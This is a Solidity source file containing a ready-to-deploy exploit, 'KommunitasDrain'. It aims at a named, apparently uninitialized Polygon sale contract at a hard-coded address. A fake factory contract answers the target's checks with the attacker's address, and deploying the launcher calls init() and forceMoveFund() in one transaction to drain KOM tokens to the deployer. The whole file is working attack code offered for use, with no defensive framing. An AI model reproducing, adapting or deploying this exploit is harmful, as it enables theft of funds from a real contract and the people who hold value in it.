// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IERC20Kom {
    function balanceOf(address who) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IPublicGovSale {
    function init(
        uint128 _start,
        uint128 _duration,
        uint256 _sale,
        uint256 _price,
        uint256[4] memory _fee_d2,
        address _payment,
        string[3] calldata _nameVersionMsg,
        uint128[2] calldata _voteStartEnd
    ) external;

    function forceMoveFund() external;
}

/// @notice Runtime-code-bearing fake IGovFactory. It must be a separate deployed contract
///         because PublicGovSale.init() staticcalls factory.saleGateway(), which requires
///         code at the factory address (a calling contract's constructor has no runtime code).
contract FakeGovFactory {
    address public immutable attacker;
    address public constant SALE_IMPL = 0x3cD886be588685484528cbF6494729922E4e89c6;
    address public constant KOM = 0xC004e2318722EA2b15499D6375905d75Ee5390B8;

    constructor(address _attacker) {
        attacker = _attacker;
    }

    function attack() external {
        uint256[4] memory fees;
        string[3] memory nameVersionMsg = ["K", "1", "kommunitas"];
        uint128[2] memory voteStartEnd;

        IPublicGovSale(SALE_IMPL).init(
            0, // _start
            1, // _duration
            1, // _sale
            1, // _price
            fees,
            KOM, // _payment
            nameVersionMsg,
            voteStartEnd
        );
        IPublicGovSale(SALE_IMPL).forceMoveFund();
    }

    // IGovFactory view surface reached by init() and forceMoveFund()
    function owner() external view returns (address) {
        return address(this);
    }

    function savior() external view returns (address) {
        return address(this);
    }

    function operational() external view returns (address) {
        return attacker;
    }

    function marketing() external view returns (address) {
        return attacker;
    }

    function treasury() external view returns (address) {
        return attacker;
    }

    function saleGateway() external view returns (address) {
        return address(this);
    }

    function komV() external view returns (address) {
        return address(0);
    }

    function beacon() external view returns (address) {
        return address(0);
    }

    function allChainsStakedLength() external view returns (uint256) {
        return 0;
    }

    function allChainsStaked(uint256) external view returns (uint256) {
        return 0;
    }

    function getChainStakedIndex(uint256) external view returns (uint256) {
        return 0;
    }

    function allProjectsLength() external view returns (uint256) {
        return 0;
    }

    function allPaymentsLength() external view returns (uint256) {
        return 0;
    }

    function operationalPercentage_d2() external view returns (uint256) {
        return 0;
    }

    function marketingPercentage_d2() external view returns (uint256) {
        return 0;
    }

    function treasuryPercentage_d2() external view returns (uint256) {
        return 0;
    }
}

/// @notice Atomic single-transaction exploit launcher for the never-initialized Polygon
///         implementation PublicGovSaleEmergency3 at
///         0x3cD886be588685484528cbF6494729922E4e89c6.
///         Deployment of this launcher deploys FakeGovFactory and executes
///         init() + forceMoveFund() in the same transaction. KOM is sent directly to the
///         launcher's deployer (msg.sender) via operational(). Any dust left on the launcher
///         is swept to the attacker.
contract KommunitasDrain {
    address public constant SALE_IMPL = 0x3cD886be588685484528cbF6494729922E4e89c6;
    address public constant KOM = 0xC004e2318722EA2b15499D6375905d75Ee5390B8;

    address public immutable attacker;
    address public immutable fakeFactory;

    constructor() {
        attacker = msg.sender;
        FakeGovFactory ff = new FakeGovFactory(attacker);
        fakeFactory = address(ff);
        ff.attack();

        uint256 left = IERC20Kom(KOM).balanceOf(address(this));
        if (left > 0) {
            require(IERC20Kom(KOM).transfer(attacker, left), "KOM sweep failed");
        }
    }
}
